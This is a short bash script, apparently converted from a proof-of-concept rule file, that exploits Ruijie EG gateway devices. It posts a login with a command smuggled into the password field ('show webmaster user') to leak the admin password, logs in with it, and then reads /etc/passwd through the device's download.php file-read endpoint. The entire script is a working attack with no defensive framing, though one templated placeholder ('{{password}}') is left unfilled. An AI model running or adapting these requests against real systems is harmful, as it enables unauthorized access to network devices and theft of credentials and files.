#!/bin/bash
# Converted from pocs\ruijie-eg-file-read.yml


echo "Using ./bin/httpie.exe to run rule r0..."
./bin/httpie.exe POST "$1/login.php" "Content-Type:application/x-www-form-urlencoded" "username=admin&password=admin?show+webmaster+user
"

echo "Using ./bin/httpie.exe to run rule r1..."
./bin/httpie.exe POST "$1/login.php" "Content-Type:application/x-www-form-urlencoded" "username=admin&password={{password}}
"

echo "Using ./bin/httpie.exe to run rule r2..."
./bin/httpie.exe POST "$1/download.php?a=read_txt" "file=/etc/passwd
"
